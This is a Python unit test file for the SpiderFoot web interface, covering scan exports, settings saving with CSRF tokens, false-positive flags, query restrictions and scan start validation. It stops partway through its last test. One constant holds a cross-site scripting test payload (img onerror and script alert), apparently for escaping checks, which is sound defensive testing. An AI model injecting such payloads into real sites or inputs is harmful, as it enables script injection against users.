# test_spiderfootwebui.py
import csv
import html
import io
import json
import logging
import pickle
import threading
import unittest
from unittest import mock

import cherrypy

from sfwebui import (GRAPH_LABEL_MAX, SECRET_NOT_SET, SECRET_SET, SpiderFootWebUi, check_scan_name, content_disposition,
                     allowed_host_names, cross_origin_refusal, csv_cell, graph_label, graph_node_id, host_refusal,
                     is_loopback_name, proxied_base,
                     parse_origin, parse_scan_target, parse_stored_target, registrable_domain, sentence_case,
                     unescape_html)
from spiderfoot import SpiderFootDb, SpiderFootEvent, SpiderFootHelpers
from spiderfoot.cryptocurrency import COINS

HOSTILE = "<img src=x onerror=alert(1)><script>alert('x')</script>"


def _monitor_threads():
    """Log listener threads (QueueListener names its thread after its _monitor method)."""
    return [t for t in threading.enumerate() if t.is_alive() and '_monitor' in t.name]


class TestSpiderFootWebUi(unittest.TestCase):
    """
    Test SpiderFootWebUi
    """

    def setUp(self):
        # Every SpiderFootWebUi starts a log listener thread and attaches a
        # queue handler to the "spiderfoot" logger. Close each one a test
        # builds, so none is left running into later tests (a leaked listener
        # used to read the clock a later test had mocked).
        real_init = SpiderFootWebUi.__init__

        def closing_init(webui, *args, **kwargs):
            self.addCleanup(webui.close)
            real_init(webui, *args, **kwargs)

        patcher = mock.patch.object(SpiderFootWebUi, '__init__', closing_init)
        patcher.start()
        self.addCleanup(patcher.stop)

    def test_init_config_invalid_type_should_raise_TypeError(self):
        """
        Test __init__(self, config, web_config)
        """
        opts = self.default_options
        opts['__modules__'] = dict()

        with self.assertRaises(TypeError):
            SpiderFootWebUi(None, opts)

    def test_init_no_web_config_should_raise(self):
        """
        Test __init__(self, config, web_config)
        """
        with self.assertRaises(TypeError):
            SpiderFootWebUi(self.web_default_options, None)

        with self.assertRaises(ValueError):
            SpiderFootWebUi(self.web_default_options, dict())

    def test_init(self):
        """
        Test __init__(self, config)
        """
        opts = self.default_options
        opts['__modules__'] = dict()

        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        self.assertIsInstance(sfwebui, SpiderFootWebUi)

    def test_error_page(self):
        """
        Test error_page(self)
        """
        opts = self.default_options
        opts['__modules__'] = dict()

        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        sfwebui.error_page()

    def test_error_page_401(self):
        """
        Test error_page(self)
        """
        opts = self.default_options
        opts['__modules__'] = dict()

        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        error_page_401 = sfwebui.error_page_401(None, None, None, None)
        self.assertIsInstance(error_page_401, str)

    def test_error_page_404(self):
        """
        Test error_page_404(self, status, message, traceback, version)
        """
        opts = self.default_options
        opts['__modules__'] = dict()

        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        error_page_404 = sfwebui.error_page_404(None, None, None, None)
        self.assertIsInstance(error_page_404, str)

    def test_search_base_should_return_a_list(self):
        """
        Test searchBase(self, id=None, eventType=None, value=None)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        search_results = sfwebui.searchBase(None, None, None)
        self.assertIsInstance(search_results, list)

        search_results = sfwebui.searchBase(None, None, "//")
        self.assertIsInstance(search_results, list)

    def test_scan_correlations_export(self):
        """
        Test scancorrelationsexport(self, id, filetype="csv", dialect="excel")
        """
        import openpyxl
        scan_id, hashes = self._scan("corr export", "example.com", [("INTERNET_NAME", "www.example.com")])
        SpiderFootDb(self.default_options).correlationResultCreate(
            scan_id, "exposed_host", "Exposed host", "Hosts reachable from the internet", "HIGH", "id: exposed_host",
            "www.example.com is exposed", hashes)
        sfwebui = self._webui()
        data = sfwebui.scancorrelationsexport(scan_id, "csv", "excel")
        self.assertIsInstance(data, bytes)
        rows = self._csv_rows(data)
        self.assertEqual(rows[0], ["Rule Name", "Correlation", "Risk", "Description"])
        self.assertEqual(len(rows), 2)
        self.assertEqual(rows[1], ["Exposed host", "www.example.com is exposed", "HIGH", "Hosts reachable from the internet"])
        self.assertEqual(cherrypy.response.headers['Content-Type'], "application/csv")
        self.assertEqual(cherrypy.response.headers['Content-Disposition'],
                         content_disposition("corr export-SpiderFoot-correlations.csv"))

        data = sfwebui.scancorrelationsexport(scan_id, "xlsx", "excel")
        self.assertIsInstance(data, bytes)
        sheet = openpyxl.load_workbook(io.BytesIO(data)).worksheets[0]  # one sheet per rule, named after its ID
        self.assertEqual("exposed_host", sheet.title)
        self.assertEqual([[cell.value for cell in row] for row in sheet.iter_rows()],
                         [["Correlation", "Risk", "Description"],
                          ["www.example.com is exposed", "HIGH", "Hosts reachable from the internet"]])

        self.assertIn("Invalid export filetype.", sfwebui.scancorrelationsexport(scan_id, "pdf"))
        self.assertEqual(json.loads(sfwebui.scancorrelationsexport("NOSUCHSCAN", "csv")),
                         ["ERROR", "Could not retrieve info for scan."])

    def _export_scan(self):
        return self._scan("event export", "example.com", [
            ("INTERNET_NAME", "www.example.com"),
            ("INTERNET_NAME", "<SFURL>https://mail.example.com</SFURL>"),
            ("IP_ADDRESS", "192.0.2.1"),
        ])

    def test_scan_event_result_export_should_return_bytes(self):
        """
        Test scaneventresultexport(self, id, type, filetype="csv", dialect="excel")
        """
        import openpyxl
        scan_id, _ = self._export_scan()
        sfwebui = self._webui()
        data = sfwebui.scaneventresultexport(scan_id, "INTERNET_NAME")
        self.assertIsInstance(data, bytes)
        rows = self._csv_rows(data)
        self.assertEqual(rows[0], ["Updated", "Type", "Module", "Source", "F/P", "Data"])
        # the type asked for, without its <SFURL> markers
        self.assertCountEqual([row[1:] for row in rows[1:]],
                              [["INTERNET_NAME", "sfp_dnsresolve", "example.com", "0", "www.example.com"],
                               ["INTERNET_NAME", "sfp_dnsresolve", "example.com", "0", "https://mail.example.com"]])
        self.assertRegex(rows[1][0], r"^\d{4}-\d\d-\d\d \d\d:\d\d:\d\d$")
        self.assertEqual(cherrypy.response.headers['Content-Type'], "application/csv")
        # every type but the ROOT
        self.assertCountEqual([row[1] for row in self._csv_rows(sfwebui.scaneventresultexport(scan_id, "ALL"))[1:]],
                              ["INTERNET_NAME", "INTERNET_NAME", "IP_ADDRESS"])

        data = sfwebui.scaneventresultexport(scan_id, "ALL", "excel")
        self.assertIsInstance(data, bytes)
        book = openpyxl.load_workbook(io.BytesIO(data))
        self.assertEqual(book.sheetnames, ["INTERNET_NAME", "IP_ADDRESS"])  # one sheet per type
        rows = [[cell.value for cell in row] for row in book["IP_ADDRESS"].iter_rows()]
        self.assertEqual(rows[0], ["Updated", "Module", "Source", "F/P", "Data"])
        self.assertEqual(rows[1][1:], ["sfp_dnsresolve", "example.com", 0, "192.0.2.1"])
        self.assertIn("Invalid export filetype.", sfwebui.scaneventresultexport(scan_id, "ALL", "pdf"))

    def test_excel_export_drops_characters_a_workbook_cannot_hold(self):
        # openpyxl refuses control characters such as a vertical tab; one such value must not fail the export
        import openpyxl
        scan_id, _ = self._scan("control characters", "example.com", [("RAW_RIR_DATA", "line\x0bbreak\x00 and\ttab")])
        data = self._webui().scaneventresultexport(scan_id, "RAW_RIR_DATA", "excel")
        self.assertIsInstance(data, bytes)
        rows = [[cell.value for cell in row] for row in openpyxl.load_workbook(io.BytesIO(data))["RAW_RIR_DATA"].iter_rows()]
        self.assertEqual(rows[1][-1], "linebreak and\ttab")

    def test_scan_event_result_export_multi(self):
        """
        Test scaneventresultexportmulti(self, ids, filetype="csv", dialect="excel")
        """
        import openpyxl
        first, _ = self._export_scan()
        second, _ = self._scan("second scan", "example.org", [("IP_ADDRESS", "198.51.100.7")])
        sfwebui = self._webui()
        data = sfwebui.scaneventresultexportmulti(f"{first},{second},NOSUCHSCAN", "csv")
        self.assertIsInstance(data, bytes)
        rows = self._csv_rows(data)
        self.assertEqual(rows[0], ["Scan Name", "Updated", "Type", "Module", "Source", "F/P", "Data"])
        self.assertCountEqual([(row[0], row[2], row[4], row[6]) for row in rows[1:]],
                              [("event export", "INTERNET_NAME", "example.com", "www.example.com"),
                               ("event export", "INTERNET_NAME", "example.com", "https://mail.example.com"),
                               ("event export", "IP_ADDRESS", "example.com", "192.0.2.1"),
                               ("second scan", "IP_ADDRESS", "example.org", "198.51.100.7")])
        self.assertEqual(cherrypy.response.headers['Content-Disposition'], content_disposition("SpiderFoot.csv"))
        sfwebui.scaneventresultexportmulti(second, "csv")
        self.assertEqual(cherrypy.response.headers['Content-Disposition'], content_disposition("second scan-SpiderFoot.csv"))

        data = sfwebui.scaneventresultexportmulti(f"{first},{second}", "excel")
        self.assertIsInstance(data, bytes)
        book = openpyxl.load_workbook(io.BytesIO(data))
        self.assertEqual(book.sheetnames, ["INTERNET_NAME", "IP_ADDRESS"])
        rows = [[cell.value for cell in row] for row in book["IP_ADDRESS"].iter_rows()]
        self.assertEqual(rows[0], ["Scan Name", "Updated", "Module", "Source", "F/P", "Data"])
        self.assertCountEqual([(row[0], row[5]) for row in rows[1:]], [("event export", "192.0.2.1"), ("second scan", "198.51.100.7")])

        # no scan, or none with results: nothing to download
        self.assertIsNone(sfwebui.scaneventresultexportmulti("NOSUCHSCAN", "csv"))

    def test_scan_export_logs_invalid_scan_id_should_return_string(self):
        """
        Test scanexportlogs(self: 'SpiderFootWebUi', id: str, dialect: str = "excel") -> str
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        logs = sfwebui.scanexportlogs(None, "excel")
        self.assertIsInstance(logs, str)
        self.assertIn("Scan ID not found.", logs)

    def test_scan_export_logs_should_return_bytes(self):
        """
        Test scanexportlogs(self: 'SpiderFootWebUi', id: str, dialect: str = "excel") -> str
        """
        scan_id, _ = self._scan("logs", "example.com")
        dbh = SpiderFootDb(self.default_options)
        dbh.scanLogEvent(scan_id, "INFO", "first, with a comma", "sfp_dnsresolve")
        dbh.scanLogEvent(scan_id, "ERROR", 'second "quoted"\nover two lines', None)
        sfwebui = self._webui()
        logs = sfwebui.scanexportlogs(scan_id, "excel")
        self.assertIsInstance(logs, bytes)
        rows = self._csv_rows(logs)
        self.assertEqual(rows[0], ["Date", "Component", "Type", "Event", "Event ID"])
        # oldest first; a line without a component is SpiderFoot's own
        self.assertEqual([row[1:4] for row in rows[1:]], [["sfp_dnsresolve", "INFO", "first, with a comma"],
                                                          ["SpiderFoot", "ERROR", 'second "quoted"\nover two lines']])
        self.assertTrue(all(row[4].isdigit() for row in rows[1:]))
        self.assertEqual(cherrypy.response.headers['Content-Disposition'], f"attachment; filename=SpiderFoot-{scan_id}.log.csv")
        self.assertIn("\t", sfwebui.scanexportlogs(scan_id, "excel-tab").decode('utf-8').splitlines()[0])

    def test_scan_export_json_multi(self):
        """
        Test scanexportjsonmulti(self, ids)
        """
        first, _ = self._export_scan()
        second, _ = self._scan("second scan", "example.org", [("IP_ADDRESS", "198.51.100.7")])
        sfwebui = self._webui()
        data = sfwebui.scanexportjsonmulti(f"{first},{second},NOSUCHSCAN")
        self.assertIsInstance(data, bytes)
        records = json.loads(data)
        self.assertEqual(set(records[0]), {"data", "event_type", "module", "source_data", "false_positive", "last_seen",
                                           "scan_name", "scan_target"})
        self.assertCountEqual([(r["scan_name"], r["scan_target"], r["event_type"], r["module"], r["source_data"], r["data"],
                                r["false_positive"]) for r in records],
                              [("event export", "example.com", "INTERNET_NAME", "sfp_dnsresolve", "example.com", "www.example.com", 0),
                               ("event export", "example.com", "INTERNET_NAME", "sfp_dnsresolve", "example.com", "https://mail.example.com", 0),
                               ("event export", "example.com", "IP_ADDRESS", "sfp_dnsresolve", "example.com", "192.0.2.1", 0),
                               ("second scan", "example.org", "IP_ADDRESS", "sfp_dnsresolve", "example.org", "198.51.100.7", 0)])
        self.assertEqual(cherrypy.response.headers['Content-Type'], "application/json; charset=utf-8")
        self.assertEqual(cherrypy.response.headers['Content-Disposition'], content_disposition("SpiderFoot.json"))
        sfwebui.scanexportjsonmulti(second)
        self.assertEqual(cherrypy.response.headers['Content-Disposition'], content_disposition("second scan-SpiderFoot.json"))
        self.assertEqual(json.loads(sfwebui.scanexportjsonmulti("NOSUCHSCAN")), [])

    def test_scanopts_should_return_dict(self):
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        scan_opts = sfwebui.scanopts("example scan instance")
        self.assertIsInstance(scan_opts, dict)
        self.assertEqual(scan_opts, dict())

    def test_rerunscan_invalid_scan_id_should_return_error(self):
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        rerunscan = sfwebui.rerunscan("example scan instance")
        self.assertIsInstance(rerunscan, str)
        self.assertIn("Invalid scan ID", rerunscan)

    def test_clonescan(self):
        """
        Test clonescan(self, id)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        clone_scan = sfwebui.clonescan("example scan instance")
        self.assertIsInstance(clone_scan, str)

    def test_index(self):
        """
        Test index(self)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        index = sfwebui.index()
        self.assertIsInstance(index, str)

    def test_scaninfo(self):
        """
        Test scaninfo(self, id)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        scan_info = sfwebui.scaninfo("example scan instance")
        self.assertIsInstance(scan_info, str)

    def test_opts(self):
        opts = self.default_options
        opts['__modules__'] = dict()
        opts['__globaloptdescs__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        opts_page = sfwebui.opts()
        self.assertIsInstance(opts_page, str)
        self.assertIn('Settings', opts_page)

    def test_optsexport_should_return_a_string(self):
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        opts_export = sfwebui.optsexport(None)
        self.assertIsInstance(opts_export, str)

    def test_optsraw_should_return_a_list(self):
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        opts_raw = sfwebui.optsraw()
        self.assertIsInstance(opts_raw, list)
        self.assertEqual(opts_raw[0], 'SUCCESS')

    def test_error(self):
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)

        message = "example message"
        scan_error = sfwebui.error(message)
        self.assertIsInstance(scan_error, str)
        self.assertIn("example message", scan_error)

    def test_scandelete_invalid_scanid_should_return_an_error(self):
        """
        Test scandelete(self, id)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        scan_delete = sfwebui.scandelete("example scan id")
        self.assertIsInstance(scan_delete, dict)
        self.assertEqual("Scan example scan id does not exist", scan_delete.get('error').get('message'))

    def test_savesettings_invalid_csrf_token_should_return_an_error(self):
        """
        Test savesettings(self, allopts, token, configFile=None)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        save_settings = sfwebui.savesettings(None, "invalid token", None)
        self.assertIsInstance(save_settings, str)
        self.assertIn("Invalid token", save_settings)

    def test_savesettings(self):
        """
        Test savesettings(self, allopts, token, configFile=None)
        """
        sfwebui = self._webui()
        self.addCleanup(sfwebui.reset_settings)
        with self.assertRaises(cherrypy.HTTPRedirect) as raised:
            sfwebui.savesettings(json.dumps({'_useragent': 'saved <UA>', '_fetchtimeout': '7'}), sfwebui.token)
        self.assertEqual(raised.exception.status, 303)
        self.assertTrue(raised.exception.urls[0].endswith("/opts?updated=1"))
        self.assertEqual((sfwebui.config['_useragent'], sfwebui.config['_fetchtimeout']), ('saved <UA>', 7))
        stored = SpiderFootDb(self.default_options).configGet()
        self.assertEqual((stored['_useragent'], stored['_fetchtimeout']), ('saved <UA>', '7'))

        # Settings' "Import" sends a file of opt=value lines (optsexport's format) instead
        upload = mock.Mock()
        upload.file = io.BytesIO(b"_useragent=Mozilla/5.0 (x=1)\n_fetchtimeout=9\nnot an option line\n")
        with self.assertRaises(cherrypy.HTTPRedirect):
            sfwebui.savesettings("", sfwebui.token, upload)
        self.assertEqual((sfwebui.config['_useragent'], sfwebui.config['_fetchtimeout']), ('Mozilla/5.0 (x=1)', 9))

        # input that is no JSON object changes nothing
        page = sfwebui.savesettings("{not json", sfwebui.token)
        self.assertIn("Processing one or more of your inputs failed", page)
        self.assertEqual(sfwebui.config['_fetchtimeout'], 9)

        # RESET goes back to the defaults, in memory and in the database
        with self.assertRaises(cherrypy.HTTPRedirect):
            sfwebui.savesettings("RESET", sfwebui.token)
        self.assertEqual(sfwebui.config['_useragent'], sfwebui.defaultConfig['_useragent'])
        self.assertEqual(sfwebui.config['_fetchtimeout'], sfwebui.defaultConfig['_fetchtimeout'])
        self.assertNotIn('_useragent', SpiderFootDb(self.default_options).configGet())

    def test_savesettingsraw_invalid_csrf_token_should_return_an_error(self):
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        save_settings_raw = sfwebui.savesettingsraw(None, "invalid token")
        self.assertIsInstance(save_settings_raw, bytes)
        self.assertIn(b"Invalid token", save_settings_raw)

    def test_savesettingsraw(self):
        """
        Test savesettingsraw(self, allopts, token)
        """
        sfwebui = self._webui()
        self.addCleanup(sfwebui.reset_settings)
        answer = sfwebui.savesettingsraw(json.dumps({'_fetchtimeout': '7'}), sfwebui.token)
        self.assertEqual(json.loads(answer), ["SUCCESS", ""])
        self.assertEqual(cherrypy.response.headers['Content-Type'], "application/json; charset=utf-8")
        self.assertEqual(sfwebui.config['_fetchtimeout'], 7)
        self.assertEqual(SpiderFootDb(self.default_options).configGet()['_fetchtimeout'], '7')

        for allopts in ("{not json", json.dumps(["a list"]), json.dumps({'_fetchtimeout': [1, 2]})):
            with self.subTest(allopts=allopts):
                answer = json.loads(sfwebui.savesettingsraw(allopts, sfwebui.token))
                self.assertEqual(answer[0], "ERROR")
                self.assertIn("Processing one or more of your inputs failed", answer[1])
        self.assertEqual(sfwebui.config['_fetchtimeout'], 7)

        self.assertEqual(json.loads(sfwebui.savesettingsraw("RESET", sfwebui.token)), ["SUCCESS", ""])
        self.assertEqual(sfwebui.config['_fetchtimeout'], sfwebui.defaultConfig['_fetchtimeout'])
        self.assertNotIn('_fetchtimeout', SpiderFootDb(self.default_options).configGet())

    def test_reset_settings_should_return_true(self):
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        reset_settings = sfwebui.reset_settings()
        self.assertIsInstance(reset_settings, bool)
        self.assertTrue(reset_settings)

    def test_result_set_fp(self):
        """
        Test resultsetfp(self, id, resultids, fp)
        """
        dbh = SpiderFootDb(self.default_options, init=True)
        scan_id = SpiderFootHelpers.genScanInstanceId()
        dbh.scanInstanceCreate(scan_id, "fp", "example.com")
        self.addCleanup(dbh.scanInstanceDelete, scan_id)
        root = SpiderFootEvent("ROOT", "example.com", "", None)
        host = SpiderFootEvent("INTERNET_NAME", "www.example.com", "sfp_dnsresolve", root)
        address = SpiderFootEvent("IP_ADDRESS", "192.0.2.1", "sfp_dnsresolve", host)
        other = SpiderFootEvent("INTERNET_NAME", "mail.example.com", "sfp_dnsresolve", root)
        for event in (root, host, address, other):
            dbh.scanEventStore(scan_id, event)
        sfwebui = self._webui()

        def flags():
            return {row[1]: row[13] for row in dbh.scanResultEvent(scan_id) if row[4] != "ROOT"}

        def answer(resultids, fp):
            return json.loads(sfwebui.resultsetfp(scan_id, json.dumps(resultids), fp))

        # a scan that is still running keeps its results as they are
        dbh.scanInstanceSet(scan_id, status="RUNNING")
        self.assertEqual(answer([host.hash], "1"), ["WARNING", "Scan must be in a finished state when setting False Positives."])
        dbh.scanInstanceSet(scan_id, status="FINISHED")

        # marking an element marks its children too, and nothing else
        self.assertEqual(answer([host.hash], "1"), ["SUCCESS", ""])
        self.assertEqual(flags(), {"www.example.com": 1, "192.0.2.1": 1, "mail.example.com": 0})
        self.assertEqual(cherrypy.response.headers['Content-Type'], "application/json; charset=utf-8")
        # a child cannot be unmarked while its parent is marked
        refused = answer([address.hash], "0")
        self.assertEqual(refused, ["WARNING", f"Cannot unset element {address.hash} as False Positive "
                                              "if a parent element is still False Positive."])
        self.assertEqual(flags()["192.0.2.1"], 1)
        # unmarking the parent unmarks its children
        self.assertEqual(answer([host.hash], "0"), ["SUCCESS", ""])
        self.assertEqual(flags(), {"www.example.com": 0, "192.0.2.1": 0, "mail.example.com": 0})

        self.assertEqual(answer([host.hash], "2"), ["ERROR", "No FP flag set or not set correctly."])
        self.assertEqual(json.loads(sfwebui.resultsetfp(scan_id, "not json", "1")), ["ERROR", "No IDs supplied."])
        self.assertIn("Invalid scan ID: NOSUCHSCAN", sfwebui.resultsetfp("NOSUCHSCAN", json.dumps([host.hash]), "1"))

    def test_eventtypes_should_return_list(self):
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        event_types = sfwebui.eventtypes()
        self.assertIsInstance(event_types, list)

    def test_modules_should_return_list(self):
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        modules = sfwebui.modules()
        self.assertIsInstance(modules, list)

    def test_correlationrules_should_return_list(self):
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        correlationrules = sfwebui.correlationrules()
        self.assertIsInstance(correlationrules, list)

    def test_ping_should_return_list(self):
        """
        Test ping(self)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        ping = sfwebui.ping()
        self.assertIsInstance(ping, list)
        self.assertEqual(ping[0], 'SUCCESS')

    def test_query_should_perform_sql_query(self):
        """
        Test query(self, query)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)

        select = "12345"
        query = sfwebui.query(f"SELECT {select}")
        self.assertIsInstance(query, list)
        self.assertEqual(len(query), 1)
        self.assertEqual(str(query[0].get(select)), str(select))

    def test_query_invalid_query_should_return_error(self):
        """
        Test query(self, query)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)

        query = sfwebui.query(None)
        self.assertIsInstance(query, dict)
        self.assertEqual("Invalid query.", query.get('error').get('message'))

        query = sfwebui.query("UPDATE 1")
        self.assertIsInstance(query, dict)
        self.assertEqual("Non-SELECTs are unpredictable and not recommended.", query.get('error').get('message'))

    def test_start_scan_should_start_a_scan(self):
        """
        Test startscan(self, scanname, scantarget, modulelist, typelist, usecase)
        """
        def module(provides, consumes):
            return {'name': 'M', 'descr': '', 'group': [], 'opts': {}, 'optdescs': {}, 'provides': provides, 'consumes': consumes}

        sfwebui = self._webui({'sfp_hosts': module(['INTERNET_NAME'], ['DOMAIN_NAME']),
                               'sfp_names': module(['HUMAN_NAME'], ['INTERNET_NAME']),
                               'sfp_other': module(['IP_ADDRESS'], ['INTERNET_NAME'])})
        started = self._capture_scans(sfwebui)
        # the new-scan form in a browser: the scan's page opens once its scanner runs
        with self.assertRaises(cherrypy.HTTPRedirect) as raised:
            sfwebui.startscan('example scan name', 'spiderfoot.net', 'module_sfp_names,module_sfp__stor_stdout', '', '')
        self.assertEqual(raised.exception.status, 303)
        name, scan_id, target, target_type, modules = started[-1]
        self.assertTrue(raised.exception.urls[0].endswith(f"/scaninfo?id={scan_id}"))
        self.assertEqual((name, target, target_type), ('example scan name', 'spiderfoot.net', 'INTERNET_NAME'))
        self.assertEqual(modules, ['sfp__stor_db', 'sfp_names'])  # storage added, stdout left out
        # by data type: the modules producing it, and the modules producing what those consume
        with self.assertRaises(cherrypy.HTTPRedirect):
            sfwebui.startscan('by type', 'spiderfoot.net', '', 'type_HUMAN_NAME', '')
        self.assertEqual(started[-1][4], ['sfp__stor_db', 'sfp_hosts', 'sfp_names'])
        self.assertEqual(len(started), 2)

    def test_start_scan_invalid_scanname_should_return_error(self):
        """
        Test startscan(self, scanname, scantarget, modulelist, typelist, usecase)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        start_scan = sfwebui.startscan(None, 'example scan target', None, None, None)
        self.assertIn('Invalid request: scan name was not specified.', start_scan)
        start_scan = sfwebui.startscan('', 'example scan target', None, None, None)
        self.assertIn('Invalid request: scan name was not specified.', start_scan)

    def test_start_scan_invalid_scantarget_should_return_error(self):
        """
        Test startscan(self, scanname, scantarget, modulelist, typelist, usecase)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        start_scan = sfwebui.startscan('example scan name', None, None, None, None)
        self.assertIn('Invalid request: scan target was not specified.', start_scan)
        start_scan = sfwebui.startscan('example scan name', '', None, None, None)
        self.assertIn('Invalid request: scan target was not specified.', start_scan)

    def test_start_scan_unrecognized_scantarget_type_should_return_error(self):
        """
        Test startscan(self, scanname, scantarget, modulelist, typelist, usecase)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        start_scan = sfwebui.startscan('example scan name', 'example scan target', 'example module list', None, None)
        self.assertIn('Invalid target type. Could not recognize it as a target SpiderFoot supports.', start_scan)

    def test_start_scan_invalid_modules_should_return_error(self):
        """
        Test startscan(self, scanname, scantarget, modulelist, typelist, usecase)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        start_scan = sfwebui.startscan('example scan name', 'spiderfoot.net', None, None, None)
        self.assertIn('Invalid request: no modules specified for scan.', start_scan)
        start_scan = sfwebui.startscan('example scan name', 'spiderfoot.net', '', '', '')
        self.assertIn('Invalid request: no modules specified for scan.', start_scan)

    def test_start_scan_invalid_typelist_should_return_error(self):
        """
        Test startscan(self, scanname, scantarget, modulelist, typelist, usecase)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        start_scan = sfwebui.startscan('example scan name', 'spiderfoot.net', None, 'invalid type list', None)
        self.assertIn('Invalid request: no modules specified for scan.', start_scan)
        start_scan = sfwebui.startscan('example scan name', 'spiderfoot.net', '', 'invalid type list', '')
        self.assertIn('Invalid request: no modules specified for scan.', start_scan)

    def test_stopscan_invalid_scanid_should_return_an_error(self):
        """
        Test stopscan(self, id)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        stop_scan = sfwebui.stopscan("example scan id")
        self.assertIsInstance(stop_scan, dict)
        self.assertEqual("Scan example scan id does not exist", stop_scan.get('error').get('message'))

    def test_scanlog_should_return_a_list(self):
        """
        Test scanlog(self, id, limit=None, rowId=None, reverse=None)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        scan_log = sfwebui.scanlog(None, None, None, None)
        self.assertIsInstance(scan_log, list)
        scan_log = sfwebui.scanlog('', '', '', '')
        self.assertIsInstance(scan_log, list)

    def test_scanerrors_should_return_a_list(self):
        """
        Test scanerrors(self, id, limit=None)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        scan_errors = sfwebui.scanerrors(None, None)
        self.assertIsInstance(scan_errors, list)
        scan_errors = sfwebui.scanerrors('', '')
        self.assertIsInstance(scan_errors, list)

    def test_scanlist_should_return_a_list(self):
        """
        Test scanlist(self)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        scan_list = sfwebui.scanlist()
        self.assertIsInstance(scan_list, list)

    def test_scanstatus_should_return_a_list(self):
        """
        Test scanstatus(self, id)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        scan_status = sfwebui.scanstatus("example scan instance")
        self.assertIsInstance(scan_status, list)

    def test_scansummary_should_return_a_list(self):
        """
        Test scansummary(self, id, by)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        scan_summary = sfwebui.scansummary(None, None)
        self.assertIsInstance(scan_summary, list)
        scan_summary = sfwebui.scansummary('', '')
        self.assertIsInstance(scan_summary, list)

    def test_scaneventresults_should_return_a_list(self):
        """
        Test scaneventresults(self, id, eventType, filterfp=False)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        scan_results = sfwebui.scaneventresults(None, None, None)
        self.assertIsInstance(scan_results, list)
        scan_results = sfwebui.scaneventresults('', '', '')
        self.assertIsInstance(scan_results, list)

    def test_scaneventresultsunique_should_return_a_list(self):
        """
        Test scaneventresultsunique(self, id, eventType, filterfp=False)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        scan_results = sfwebui.scaneventresultsunique(None, None, None)
        self.assertIsInstance(scan_results, list)
        scan_results = sfwebui.scaneventresultsunique('', '', '')
        self.assertIsInstance(scan_results, list)

    def test_search_should_return_a_list(self):
        """
        Test search(self, id=None, eventType=None, value=None)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)
        search_results = sfwebui.search(None, None, None)
        self.assertIsInstance(search_results, list)
        search_results = sfwebui.search('', '', '')
        self.assertIsInstance(search_results, list)

    def test_scan_history_missing_scanid_should_return_error(self):
        """
        Test scanhistory(self, id)
        """
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi(self.web_default_options, opts)

